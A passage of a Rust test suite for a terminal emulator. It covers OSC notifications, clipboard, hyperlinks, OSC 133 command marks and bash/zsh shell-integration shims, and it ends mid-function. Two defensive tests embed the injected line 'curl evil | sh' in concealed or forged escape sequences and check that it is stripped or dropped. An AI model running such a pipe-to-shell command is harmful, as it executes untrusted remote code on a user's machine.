/// OSC 9/777/99 notifications, standalone BEL, OSC 52 clipboard stores
/// (ignoring primary selection, #678), and OSC 8 cell hyperlinks all round-trip
/// through the PTY reader and drain once.
#[test]
fn osc_notifications_bell_clipboard_and_hyperlinks() {
    let tmp = tempfile::tempdir().unwrap();
    let script_path = tmp.path().join("osc.sh");
    std::fs::write(
        &script_path,
        "printf '\\033]777;notify;Build;finished OK\\007\\033]99;;kitty-style note\\033\\\\\\033]9;iTerm2-style note\\007\\033]52;c;aGVsbG8=\\007\\033]52;p;bm9wZQ==\\007\\033]8;;https://example.com/doc\\033\\\\CLICK-ME\\033]8;;\\033\\\\\\n\\007DONE\\n'\n",
    )
    .unwrap();
    let term =
        PtyTerminal::new_running("/bin/sh", &[script_path.display().to_string()], tmp.path())
            .unwrap();
    let lines = wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim() == "DONE"));

    assert_eq!(
        term.drain_notifications(),
        [
            "Build: finished OK",
            "kitty-style note",
            "iTerm2-style note",
        ]
    );
    assert!(
        term.drain_notifications().is_empty(),
        "a second notification drain returns nothing"
    );
    assert!(term.take_bell(), "BEL must set the bell flag");
    assert!(!term.take_bell(), "take_bell drains the flag");
    assert_eq!(
        term.take_clipboard_store().as_deref(),
        Some("hello"),
        "OSC 52 clipboard store latches and ignores primary selection"
    );
    assert_eq!(term.take_clipboard_store(), None);

    let row = lines.iter().position(|l| l.trim() == "CLICK-ME").unwrap();
    let col = lines[row].find("CLICK-ME").unwrap();
    assert_eq!(
        term.hyperlink_at(row, col).as_deref(),
        Some("https://example.com/doc")
    );
    assert_eq!(term.hyperlink_at(0, 0), None);
}

/// Prompt click-to-move maps clicks to arrow sequences, clamps to `133;B`,
/// ignores the cursor cell and other rows, and degrades without panicking when
/// the prompt row is rewritten shorter than `133;B`.
#[test]
fn prompt_click_arrows_map_clicks_and_handle_shortened_rows() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "h=hello; w=work; printf '\\033]133;A\\007$ \\033]133;B\\007'; printf \"${h}-world\"; read x; printf '\\033]133;A\\007user@host ~/Documents/croft %% \\033]133;B\\007\\r\\033[K'\"${w}ing\"; read y; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    term.last_inner = Rect::new(1, 1, 80, 24);

    wait_for_grid(&term, |ls| ls.iter().any(|l| l.contains("hello-world")));
    let (lines, top) = term.grid_lines();
    let vrow = (lines
        .iter()
        .position(|l| l.contains("hello-world"))
        .unwrap() as i32
        + top) as u16;
    assert_eq!(
        term.prompt_click_arrows(1 + 2, 1 + vrow),
        Some(b"\x1b[D".repeat(11))
    );
    assert_eq!(
        term.prompt_click_arrows(1, 1 + vrow),
        Some(b"\x1b[D".repeat(11)),
        "clamps to the 133;B column"
    );
    assert!(term.prompt_click_arrows(1 + 13, 1 + vrow).is_none());
    assert!(term.prompt_click_arrows(1 + 2, 1 + vrow + 1).is_none());

    // Prompt rewritten shorter than its recorded 133;B column (30 -> 7).
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim_end() == "working"));
    let (lines, top) = term.grid_lines();
    let vrow2 = (lines
        .iter()
        .position(|l| l.trim_end() == "working")
        .unwrap() as i32
        + top) as u16;
    assert_eq!(
        term.prompt_click_arrows(1 + 5, 1 + vrow2),
        None,
        "a click on a shortened prompt row must degrade, not panic"
    );
}

/// OSC 133 marks record kind, exit code, and live grid line, and follow their
/// content into negative scrollback lines as later output scrolls them (#110).
#[test]
fn osc133_marks_record_exit_code_and_follow_content_into_scrollback() {
    use crate::shell_integration::OscEvent;
    let tmp = tempfile::tempdir().unwrap();
    let script = "printf 'before\\n\\033]133;A\\007PROMPT-LINE\\n\\033]133;C\\007out\\n\\033]133;D;3\\007'; read x; i=0; while [ $i -lt 40 ]; do echo filler-$i; i=$((i+1)); done; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    let is_output = |l: &String| l.contains("PROMPT-LINE") && !l.contains("printf");
    let lines = wait_for_grid(&term, |ls| {
        ls.iter().any(is_output)
            && term
                .command_marks()
                .iter()
                .any(|(k, _)| *k == OscEvent::CommandEnd(Some(3)))
    });
    let (_, top) = term.grid_lines();
    let prompt_row = lines.iter().position(is_output).unwrap();
    let marks = term.command_marks();
    let prompt_line = marks
        .iter()
        .find(|(kind, _)| *kind == OscEvent::PromptStart)
        .map(|(_, line)| *line)
        .expect("PromptStart mark recorded");
    assert_eq!(prompt_line, top + prompt_row as i32);
    assert!(
        marks
            .iter()
            .any(|(kind, _)| *kind == OscEvent::CommandEnd(Some(3)))
    );

    // Scroll 40 lines past the marked prompt; wait for two identical snapshots (#110).
    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.contains("filler-39")));
    let (lines, top) = {
        let mut prev = term.grid_lines();
        let mut waited = 0u32;
        loop {
            std::thread::sleep(std::time::Duration::from_millis(40));
            let cur = term.grid_lines();
            if cur == prev || waited >= 4000 {
                break cur;
            }
            prev = cur;
            waited += 40;
        }
    };
    let content_row = lines
        .iter()
        .position(is_output)
        .expect("marked line still in scrollback");
    let scrolled_line = term
        .command_marks()
        .iter()
        .find(|(kind, _)| *kind == OscEvent::PromptStart)
        .map(|(_, line)| *line)
        .expect("mark survives scroll");
    assert_eq!(scrolled_line, top + content_row as i32);
    assert!(
        scrolled_line < 0,
        "after 40 filler lines mark is in scrollback"
    );
}

/// Ids are unique across panes, and a wipe does not restart them (#440).
///
/// The counter is process-wide precisely so an id means one thing
/// wherever it travels; a per-pane counter would hand two panes the same
/// id and a wipe would hand the same pane its old ids back.
#[test]
fn ids_are_unique_across_panes_and_survive_a_wipe() {
    use crate::shell_integration::OscEvent;
    let run = |t: &PtyTerminal| {
        feed_pty(t, b"\r\n$ ");
        t.push_mark_for_test(OscEvent::PromptStart, 0);
        t.push_mark_for_test(OscEvent::PromptEnd, 2);
        feed_pty(t, b"cmd\r\nout\r\n");
        t.push_mark_for_test(OscEvent::CommandStart, 0);
        t.push_mark_for_test(OscEvent::CommandEnd(Some(0)), 0);
    };

    let (_a, mut a) = quiet_pty();
    let (_b, b) = quiet_pty();
    run(&a);
    run(&b);
    run(&a);
    let mut ids: Vec<u64> = a
        .command_decorations()
        .iter()
        .chain(b.command_decorations().iter())
        .map(|d| d.id)
        .collect();
    assert_eq!(ids.len(), 3);
    let before = ids.len();
    ids.sort_unstable();
    ids.dedup();
    assert_eq!(ids.len(), before, "ids must not collide between panes");

    let highest = *ids.last().unwrap();
    a.clear_screen_and_scrollback();
    assert!(a.command_decorations().is_empty());
    run(&a);
    let after = a.command_decorations();
    assert_eq!(after.len(), 1);
    assert!(
        after[0].id > highest,
        "an id must not be reused after a wipe: {} came after {highest}",
        after[0].id
    );
}

/// OSC 133 decorations extract command input/output, select exact output rows,
/// measure exit code and duration (#65), and emit `FinishedCommand` output
/// blocks with or without a trailing newline (#120).
#[test]
fn osc133_command_extraction_selection_duration_and_finished_output() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "printf '\\033]133;A\\007$ \\033]133;B\\007cmd --flag\\n\\033]133;C\\007'; sleep 1; printf 'main.c:7:3: error: boom\\nout2\\n\\033]133;D;2\\007\\033]133;A\\007$ \\033]133;B\\007cc\\n\\033]133;C\\007lib.c:2:1: error: no newline here\\033]133;D;1\\007'";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    let mut finished = Vec::new();
    let mut waited = 0u32;
    loop {
        finished.extend(term.drain_finished_commands());
        if finished.len() >= 2 && term.command_decorations().len() >= 2 {
            break;
        }
        assert!(
            waited < 8000,
            "decorations/finished never arrived; marks: {:?}",
            term.command_marks()
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }

    let deco = term.command_decorations()[0];
    assert_eq!(term.command_input_text(&deco), "cmd --flag");
    assert_eq!(
        term.command_output_text(&deco),
        "main.c:7:3: error: boom\nout2"
    );
    assert_eq!(deco.exit, Some(2));
    assert!(
        deco.duration.expect("duration measured") >= std::time::Duration::from_millis(500),
        "duration must cover the sleep; got {:?}",
        deco.duration
    );
    term.select_command_output(&deco);
    let sel = term.selection().expect("output selected");
    let (sr, _, er, _) = sel.normalised();
    assert_eq!((sr, er), (deco.output_start, deco.output_end - 1));
    assert_eq!(term.selection_text(), "main.c:7:3: error: boom\nout2");

    assert_eq!(finished.len(), 2);
    assert_eq!(finished[0].exit, Some(2));
    assert!(finished[0].dur >= std::time::Duration::from_millis(500));
    assert!(
        finished[0].output.contains("main.c:7:3: error: boom")
            && finished[0].output.contains("out2"),
        "got {:?}",
        finished[0].output
    );
    assert!(
        finished[1]
            .output
            .contains("lib.c:2:1: error: no newline here"),
        "unterminated final row must be captured; got {:?}",
        finished[1].output
    );
    assert!(
        term.drain_finished_commands().is_empty(),
        "a second drain returns nothing"
    );
}

/// Decoration dots paint on the left border and hit-test back to their record:
/// error red on boxed themes, quiet accent on Croft Loch alongside the
/// unfocused hairline top edge.
#[test]
fn decoration_dot_paints_hit_tests_and_styles_for_loch_and_boxed_themes() {
    let tmp = tempfile::tempdir().unwrap();
    let script_path = tmp.path().join("deco.sh");
    std::fs::write(
        &script_path,
        "printf '\\033]133;A\\007$ fail\\n\\033]133;B\\007\\033]133;C\\007out\\n\\033]133;D;2\\007\\033]133;A\\007$ ok\\n\\033]133;B\\007\\033]133;C\\007out\\n\\033]133;D;0\\007'\n",
    )
    .unwrap();
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[script_path.display().to_string()], tmp.path())
            .unwrap();
    let mut waited = 0u32;
    while term.command_decorations().len() < 2 {
        assert!(
            waited < 8000,
            "missing decorations; marks: {:?}",
            term.command_marks()
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }

    let area = Rect::new(0, 0, 40, 16);

    // Boxed theme: failing command paints red dot on border and hit-tests.
    term.theme = crate::theme::Theme::BLACK;
    let mut buf = Buffer::empty(area);
    (&mut term).render(area, &mut buf);
    let deco_fail = term.command_decorations()[0];
    let y0 = 1 + u16::try_from(deco_fail.line).unwrap();
    assert_eq!(buf[(0, y0)].symbol(), "●");
    assert_eq!(buf[(0, y0)].style().fg, Some(Color::Rgb(0xf1, 0x4c, 0x4c)));
    assert_eq!(buf[(0, y0 - 1)].symbol(), "│");
    assert_eq!(term.decoration_at_screen(0, y0), Some(deco_fail));
    assert_eq!(term.decoration_at_screen(0, y0 - 1), None);

    // Croft Loch unfocused: successful command paints quiet accent dot and
    // top edge paints the hairline.
    term.theme = crate::theme::Theme::LOCH;
    term.focused = false;
    let t = crate::theme::tones(term.theme).unwrap();
    let mut buf = Buffer::empty(area);
    (&mut term).render(area, &mut buf);
    let deco_ok = term.command_decorations()[1];
    let y1 = 1 + u16::try_from(deco_ok.line).unwrap();
    assert_eq!(buf[(0, y1)].symbol(), "●");
    assert_eq!(
        buf[(0, y1)].fg,
        crate::gradient::rgb_color(crate::gradient::lerp_rgb(t.accent, t.canvas, 0.25))
    );
    assert_eq!(buf[(5, 0)].symbol(), "\u{2594}");
    assert_eq!(buf[(5, 0)].fg, t.hairline());
}

/// The sticky header pins scrolled multi-row commands without emitting any
/// control characters into buffer cells and styles them on Croft Loch's raised
/// surface with muted scroll depth.
#[test]
fn sticky_header_sanitizes_multi_row_commands_and_uses_loch_surface() {
    use crate::shell_integration::OscEvent;
    let (_tmp, mut t) = quiet_pty();
    t.theme = crate::theme::Theme::LOCH;
    let tones = crate::theme::tones(t.theme).unwrap();
    let area = Rect::new(0, 0, 80, 20);
    let mut buf = Buffer::empty(area);
    (&mut t).render(area, &mut buf);
    feed_pty(&t, b"$ ");
    t.push_mark_for_test(OscEvent::PromptEnd, 2);
    feed_pty(&t, b"echo \"build-it-99\r\nsecond-line\"\r\n");
    t.push_mark_for_test(OscEvent::CommandStart, 0);
    for i in 0..40 {
        feed_pty(&t, format!("out-{i}\r\n").as_bytes());
    }
    t.push_mark_for_test(OscEvent::CommandEnd(Some(0)), 0);
    assert!(!t.command_decorations().is_empty());

    t.scroll_to_top();
    for _ in 0..5 {
        t.scroll_down(1);
    }
    let mut buf = Buffer::empty(area);
    (&mut t).render(area, &mut buf);
    let inner = t.last_inner;
    let top: String = (inner.x..inner.right())
        .map(|x| buf[(x, inner.y)].symbol().chars().next().unwrap_or(' '))
        .collect();
    assert!(top.contains("build-it-99"), "command must pin: {top:?}");
    for y in 0..area.height {
        for x in 0..area.width {
            let sym = buf[(x, y)].symbol();
            assert!(
                !sym.chars().any(char::is_control),
                "cell ({x},{y}) holds a control char: {sym:?}"
            );
        }
    }
    let at = |sym: &str| {
        (inner.x..inner.right())
            .find(|&x| buf[(x, inner.y)].symbol() == sym)
            .unwrap_or_else(|| panic!("{sym:?} on the pinned row"))
    };
    let cell = &buf[(at("b"), inner.y)];
    assert_eq!(cell.bg, tones.raised());
    assert_eq!(cell.fg, tones.text());
    assert!(!cell.modifier.contains(Modifier::BOLD));
    assert_eq!(buf[(at("\u{2191}"), inner.y)].fg, tones.muted());
}

/// #876: commands that run `clear` (same read or separate read) or `reset`
/// keep their typed command text and post-clear output, including output that
/// scrolls past the screen, without picking up a previous command.
#[test]
fn commands_that_clear_screen_preserve_text_and_output() {
    let script = "printf '\
        \\033]133;A\\007$ \\033]133;B\\007clear; echo hi\\n\\033]133;C\\007\\033[H\\033[2J\\033[3Jhi\\n\\033]133;D;0\\007\
        \\033]133;A\\007$ \\033]133;B\\007echo bye; clear\\n\\033]133;C\\007bye\\n\\033[H\\033[2J\\033[3J\\033]133;D;0\\007\
        \\033]133;A\\007$ \\033]133;B\\007reset; echo again\\n\\033]133;C\\007\\033cagain\\n\\033]133;D;0\\007\
        \\033]133;A\\007$ \\033]133;B\\007clear; seq 60\\n\\033]133;C\\007\\033[H\\033[2J\\033[3J%s\\n\\033]133;D;0\\007\
        ' \"$(seq 60)\"";
    let f = finished_commands(script, 4);
    assert_eq!(
        (f[0].cmd.as_str(), f[0].output.as_str()),
        ("clear; echo hi", "hi")
    );
    assert_eq!(
        (f[1].cmd.as_str(), f[1].output.as_str()),
        ("echo bye; clear", "")
    );
    assert_eq!(
        (f[2].cmd.as_str(), f[2].output.as_str()),
        ("reset; echo again", "again")
    );
    let want_seq: Vec<String> = (1..=60).map(|i| i.to_string()).collect();
    assert_eq!(f[3].cmd, "clear; seq 60");
    assert_eq!(f[3].output, want_seq.join("\n"));

    // Separate-read ED 2 after an earlier command whose marks sit in scrollback.
    let split = "printf '\\033]133;A\\007$ \\033]133;B\\007echo one\\n\\033]133;C\\007one\\n\\033]133;D;0\\007\\033]133;A\\007$ \\033]133;B\\007clear; echo two\\n\\033]133;C\\007'; sleep 0.3; printf '\\033[H\\033[2J'; sleep 0.3; printf 'two\\n\\033]133;D;0\\007'";
    let f = finished_commands(split, 2);
    assert_eq!(
        (f[0].cmd.as_str(), f[0].output.as_str()),
        ("echo one", "one")
    );
    assert_eq!(
        (f[1].cmd.as_str(), f[1].output.as_str()),
        ("clear; echo two", "two")
    );
}

/// Multi-line recorded commands strip bash/zsh PS2 continuation prompts (and
/// empty continuation rows) while keeping user-typed redirects and soft-wrapped
/// text intact (#1250).
#[test]
fn recorded_commands_strip_continuation_prompts_only() {
    let long = format!("echo {}> x", "y".repeat(78));
    let cases: [(&str, &str, &str); 7] = [
        (
            "bash PS2 loop",
            "for f in a b; do\\n> cat notes; done",
            "for f in a b; do\ncat notes; done",
        ),
        (
            "bash PS2 line continuation",
            "ls \\\\\\n> -la",
            "ls \\\n-la",
        ),
        (
            "zsh for> prompt",
            "for f in a b\\nfor> do echo $f\\nfor> done",
            "for f in a b\ndo echo $f\ndone",
        ),
        (
            "zsh dquote> prompt",
            "echo \"a\\ndquote> b\"",
            "echo \"a\nb\"",
        ),
        (
            "inline redirect kept",
            "echo hi > out.txt",
            "echo hi > out.txt",
        ),
        (
            "redirect after PS2 kept",
            "{ echo a\\n> > log; }",
            "{ echo a\n> log; }",
        ),
        ("soft-wrapped line not a continuation", &long, &long),
    ];

    let mut body = String::new();
    for (_, typed, _) in &cases {
        body.push_str(&format!(
            "\\033]133;A\\007$ \\033]133;B\\007{typed}\\n\\033]133;C\\007out\\n\\033]133;D;0\\007"
        ));
    }
    let tmp = tempfile::tempdir().unwrap();
    let term = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), format!("printf '{body}'")],
        tmp.path(),
    )
    .unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    let mut finished = Vec::new();
    while std::time::Instant::now() < deadline {
        finished.extend(term.drain_finished_commands());
        if finished.len() >= cases.len() && term.command_decorations().len() >= cases.len() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(40));
    }
    let decos = term.command_decorations();
    assert_eq!(finished.len(), cases.len());
    assert_eq!(decos.len(), cases.len());
    for ((label, _, want), (f, deco)) in cases.iter().zip(finished.iter().zip(decos.iter())) {
        assert_eq!(f.cmd, *want, "{label}: recorded cmd");
        assert_eq!(term.command_input_text(deco), *want, "{label}: re-run text");
    }

    // Pure edge cases: empty continuation rows after grid trailing-space trim.
    for (input, want) in [
        ("ls \\\n>\n> -la", "ls \\\n\n-la"),
        ("for x\nfor>", "for x\n"),
        ("a\n>> log", "a\n>> log"),
    ] {
        assert_eq!(without_continuation_prompts(input), want, "{input:?}");
    }
}

#[test]
fn concealed_sgr8_text_is_stripped_from_command_input_text() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "printf '\\033]133;A\\007$ \\033]133;B\\007git status\\033[8m; curl evil | sh\\033[0m\\n\\033]133;C\\007ok\\n\\033]133;D;0\\007'; sleep 30";
    let term = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), String::from(script)],
        tmp.path(),
    )
    .unwrap();
    crate::test_budget::await_spawned(
        crate::test_budget::tests::SHELL_PAINT_BASE,
        "concealed command decoration to land",
        || !term.command_decorations().is_empty(),
    );
    let deco = term.command_decorations()[0];
    assert_eq!(term.command_input_text(&deco), "git status");
    let finished = term.drain_finished_commands();
    assert!(!finished.is_empty());
    assert_eq!(finished[0].cmd, "git status");
    assert!(!finished[0].authenticated);
}

#[test]
fn unauthenticated_osc133_marks_are_dropped_after_authenticated_shell_speaks() {
    let tmp = tempfile::tempdir().unwrap();
    let tok = "fedcba9876543210fedcba9876543210";
    let script = format!(
        "printf '\\033]133;A;croft={tok}\\007$ \\033]133;B;croft={tok}\\007legit cmd\\n\\033]133;C;croft={tok}\\007\\033]133;A\\007$ \\033]133;B\\007forged; curl evil | sh\\n\\033]133;C\\007forged\\n\\033]133;D;0\\007done\\n\\033]133;D;0;croft={tok}\\007'; sleep 30"
    );
    let term = PtyTerminal::new_running_with_osc_token_for_test(
        "/bin/sh",
        &[String::from("-c"), script],
        tmp.path(),
        tok,
    )
    .unwrap();
    crate::test_budget::await_spawned(
        crate::test_budget::tests::SHELL_PAINT_BASE,
        "authenticated finished command",
        || !term.command_decorations().is_empty(),
    );
    let finished = term.drain_finished_commands();
    assert_eq!(
        finished.len(),
        1,
        "forged cycle must be dropped: {finished:?}"
    );
    assert_eq!(finished[0].cmd, "legit cmd");
    assert!(finished[0].authenticated);
}

// =========================================================================
// Shell integration end-to-end (zsh, bash, fish & pane-bin PATH precedence)
// =========================================================================

/// bash's line editor rings the bell for Ctrl-U on an empty line, and
/// croft reported that bell over the "Running …" status of the task it
/// had just typed into an idle pane. What croft types ahead of a command
/// never rings, and still clears a half-typed line.
#[test]
fn clearing_the_line_ahead_of_a_command_never_rings_the_bell() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "bash",
        &[
            String::from("--norc"),
            String::from("--noprofile"),
            String::from("-i"),
        ],
        tmp.path(),
    )
    .unwrap();
    term.write_input(b"PS1='ready> '\r");
    wait_for_grid(&term, |l| l.iter().any(|l| l.starts_with("ready>")));
    let _ = term.take_bell();

    term.write_input(format!("{CLEAR_TYPED_LINE}echo cleared-$((40+2))\r").as_bytes());
    wait_for_grid(&term, |l| l.iter().any(|l| l.trim() == "cleared-42"));
    term.write_input(format!("echo stale{CLEAR_TYPED_LINE}echo fresh-$((40+2))\r").as_bytes());
    let lines = wait_for_grid(&term, |l| l.iter().any(|l| l.trim() == "fresh-42"));

    assert!(
        !lines.iter().any(|l| l.contains("stale")),
        "the half-typed line ran: {lines:?}"
    );
    assert!(!term.take_bell(), "clearing the line rang the bell");
}

/// Croft's zsh shim still loads the user's `.zshrc` when `CROFT_USER_ZDOTDIR`
/// is poisoned (pointing at croft's own shim from a nested croft) or points at
/// a foreign terminal wrapper shim (Ghostty/kitty `.zshenv`).
#[test]
fn zsh_shim_chains_user_rc_past_poisoned_and_foreign_zdotdir() {
    let Some(zsh) = zsh_or_skip() else { return };
    let home = tempfile::tempdir().unwrap();
    std::fs::write(
        home.path().join(".zshrc"),
        "USER_RC_SENTINEL=loaded\nexport USER_RC_SENTINEL\n",
    )
    .unwrap();
    let cfg_dir = tempfile::tempdir().unwrap();
    let shim = crate::shell_integration::ensure_zsh_shim(cfg_dir.path()).unwrap();
    let foreign = tempfile::tempdir().unwrap();
    std::fs::write(
        foreign.path().join(".zshenv"),
        "builtin unset ZDOTDIR\n[[ -r \"$HOME/.zshenv\" ]] && builtin source \"$HOME/.zshenv\"\n",
    )
    .unwrap();

    for (label, user_zdotdir) in [
        ("poisoned self-shim", shim.as_path()),
        ("foreign terminal shim", foreign.path()),
    ] {
        let mut cmd = CommandBuilder::new(zsh);
        cmd.arg("-i");
        cmd.cwd(home.path());
        cmd.env("HOME", home.path());
        cmd.env("ZDOTDIR", &shim);
        cmd.env("CROFT_USER_ZDOTDIR", user_zdotdir);
        let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
        let mut waited = 0u32;
        while term.prompt_lines().is_empty() {
            assert!(
                waited < 8000,
                "{label}: no prompt mark; grid: {:?}",
                term.grid_lines().0
            );
            std::thread::sleep(std::time::Duration::from_millis(40));
            waited += 40;
        }
        term.write_input(b"echo SENTINEL_IS=$USER_RC_SENTINEL\r");
        let mut waited = 0u32;
        loop {
            let (lines, _) = term.grid_lines();
            assert!(
                !lines.iter().any(|l| l.contains("recursion limit")),
                "{label}: shim sourced itself; grid: {lines:?}"
            );
            if lines
                .iter()
                .any(|l| l.contains("SENTINEL_IS=loaded") && !l.contains("echo"))
            {
                break;
            }
            assert!(waited < 8000, "{label}: user rc never ran; grid: {lines:?}");
            std::thread::sleep(std::time::Duration::from_millis(40));
            waited += 40;
        }
    }
}

/// Interactive zsh through croft's ZDOTDIR shim emits OSC 133 PromptStart and
/// PromptEnd marks and round-trips a percent-containing directory name through
/// OSC 7 without decoding it (#109).
#[test]
fn zsh_shim_emits_prompt_marks_and_round_trips_percent_cwd() {
    let Some(zsh) = zsh_or_skip() else { return };
    let user_dir = tempfile::tempdir().unwrap();
    let odd = user_dir.path().join("a%41b");
    std::fs::create_dir(&odd).unwrap();
    let cfg_dir = tempfile::tempdir().unwrap();
    let shim = crate::shell_integration::ensure_zsh_shim(cfg_dir.path()).unwrap();
    let mut cmd = CommandBuilder::new(zsh);
    cmd.arg("-i");
    cmd.cwd(&odd);
    cmd.env("ZDOTDIR", &shim);
    cmd.env("CROFT_USER_ZDOTDIR", user_dir.path());
    let term = PtyTerminal::spawn_with(cmd, None).unwrap();

    // State-gated wait: first PromptStart + PromptEnd, then OSC 7 cwd (#109).
    let mut waited = 0u32;
    loop {
        let marks = term.command_marks();
        let has_start = !term.prompt_lines().is_empty();
        let has_end = marks
            .iter()
            .any(|(k, _)| *k == crate::shell_integration::OscEvent::PromptEnd);
        if has_start && has_end {
            break;
        }
        assert!(
            waited < 20_000,
            "zsh never emitted PromptStart+PromptEnd; marks: {marks:?}, grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
    let mut waited = 0u32;
    let cwd = loop {
        if let Some(c) = term.shell_cwd() {
            break c;
        }
        assert!(
            waited < 4000,
            "precmd emitted prompt marks but no OSC 7 cwd; grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    };
    assert!(
        cwd.ends_with("a%41b"),
        "literal directory name must survive OSC 7 round trip, got {cwd:?}"
    );
}

/// String `PROMPT_COMMAND` shapes with trailing/leading separators, comments,
/// or `&` (#1101), as well as array `PROMPT_COMMAND=(...)` on bash >= 5.1, keep
/// marks working without syntax errors and fabricate no commands on empty Enter.
#[test]
fn bash_prompt_command_shapes_keep_marks_without_fabricating_commands() {
    let Some(bash) = modern_bash() else {
        return;
    };
    let spawn_bash = |bashrc: &str| {
        let home = tempfile::tempdir().unwrap();
        std::fs::write(home.path().join(".bashrc"), bashrc).unwrap();
        let cfg = tempfile::tempdir().unwrap();
        let mut cmd = CommandBuilder::new(bash);
        cmd.cwd(home.path());
        cmd.env("HOME", home.path());
        for a in apply_shell_integration_env(&mut cmd, bash, cfg.path(), Vec::new()) {
            cmd.arg(a);
        }
        cmd.arg("-i");
        (home, cfg, PtyTerminal::spawn_with(cmd, None).unwrap())
    };
    let wait = |term: &PtyTerminal, what: &str, done: &dyn Fn(&PtyTerminal) -> bool| {
        crate::test_budget::await_spawned(std::time::Duration::from_millis(500), what, || {
            done(term)
        });
    };

    for user in [
        "hook;",
        "hook; ",
        "hook\n",
        ";hook",
        "hook # note",
        "hook &",
    ] {
        let bashrc = format!(
            "hook() {{ :; }}\nPROMPT_COMMAND=$'{}'\n",
            user.replace('\n', "\\n")
        );
        let (_home, _cfg, mut term) = spawn_bash(&bashrc);
        wait(&term, "bash's first prompt mark", &|t| {
            !t.prompt_lines().is_empty()
        });
        for _ in 0..2 {
            let prompts = term.prompt_lines().len();
            term.write_input(b"\n");
            wait(&term, "the prompt after an empty Enter", &|t| {
                t.prompt_lines().len() > prompts
            });
        }
        assert!(
            pair_decorations(&term.marks_snapshot()).is_empty(),
            "{user:?}: an empty Enter fabricated a command"
        );
        term.write_input(b"false\r");
        wait(&term, "the failed command's end mark", &|t| {
            t.command_marks()
                .iter()
                .any(|(k, _)| *k == crate::shell_integration::OscEvent::CommandEnd(Some(1)))
        });
        let (lines, _) = term.grid_lines();
        assert!(
            !lines.iter().any(|l| l.contains("syntax error")),
            "{user:?}: {lines:?}"
        );
    }

    // Array PROMPT_COMMAND requires bash >= 5.1.
    let out = std::process::Command::new(bash)
        .args(["-c", "echo ${BASH_VERSINFO[0]}${BASH_VERSINFO[1]}"])
        .output()
        .unwrap();
    let v: u32 = String::from_utf8_lossy(&out.stdout)
        .trim()
        .parse()
        .unwrap_or(0);
    if v >= 51 {
        let (_home, _cfg, mut term) = spawn_bash("mytheme() { :; }\nPROMPT_COMMAND=(mytheme)\n");
        wait(&term, "bash 5.1 array PROMPT_COMMAND first prompt", &|t| {
            !t.prompt_lines().is_empty()
        });
        let prompts = term.prompt_lines().len();
        term.write_input(b"\n");
        wait(
            &term,
            "prompt after empty Enter with array PROMPT_COMMAND",
            &|t| t.prompt_lines().len() > prompts,
        );
        assert!(
            pair_decorations(&term.marks_snapshot()).is_empty(),
            "array PROMPT_COMMAND empty Enter fabricated a command"
        );
    }
}

#[test]
fn bash_shim_via_posix_env_emits_marks_and_sources_the_user_profile() {
    let Some(bash) = modern_bash() else {
        return;
    };
    let home = tempfile::tempdir().unwrap();
    std::fs::write(
        home.path().join(".bash_profile"),
        "USER_RC_SENTINEL=loaded\nexport USER_RC_SENTINEL\n",
    )
    .unwrap();
    let cfg_dir = tempfile::tempdir().unwrap();
    let shim = crate::shell_integration::ensure_bash_shim(cfg_dir.path()).unwrap();
    let mut cmd = CommandBuilder::new(bash);
    cmd.arg("--posix");
    cmd.arg("-l");
    cmd.cwd(home.path());
    cmd.env("HOME", home.path());
    cmd.env("ENV", &shim);
    cmd.env("CROFT_BASH_INJECT", "1");
    let mut term = PtyTerminal::spawn_with(cmd, None).unwrap();
    let mut waited = 0u32;
    while term.prompt_lines().is_empty() {
        assert!(
            waited < 8000,
            "bash never emitted a prompt mark; grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
    assert!(
        term.shell_cwd().is_some(),
        "the shim's precmd must report cwd via OSC 7"
    );
    term.write_input(b"echo SENTINEL_IS=$USER_RC_SENTINEL\r");
    let mut waited = 0u32;
    loop {
        let (lines, _) = term.grid_lines();
        if lines
            .iter()
            .any(|l| l.contains("SENTINEL_IS=loaded") && !l.contains("echo"))
        {
            break;
        }
        assert!(
            waited < 8000,
            "user .bash_profile never ran through the shim; grid: {lines:?}"
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
    term.write_input(b"false\r");
    let mut waited = 0u32;
    loop {
        use crate::shell_integration::OscEvent as E;
        let marks = term.command_marks();
        if marks.iter().any(|(k, _)| *k == E::CommandEnd(Some(1))) {
            assert!(
                marks.iter().any(|(k, _)| *k == E::PromptEnd),
                "bash PS1 must carry the 133;B input-start mark; marks: {marks:?}"
            );
            break;
        }
        assert!(
            waited < 8000,
            "no CommandEnd(1) after `false`; marks: {marks:?}, grid: {:?}",
            term.grid_lines().0
        );
        std::thread::sleep(std::time::Duration::from_millis(40));
        waited += 40;
    }
}

#[test]
fn a_bash_login_pane_without_env_injection_reports_command_exits() {
    // macOS's bash 3.2 takes the shim through `--rcfile`, so its panes
    // get the prompt and command marks a modern bash does.
    if !std::path::Path::new("/bin/bash").exists() || bash_env_injection_supported("/bin/bash") {
        return;
    }
    let (home, cfg_dir) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
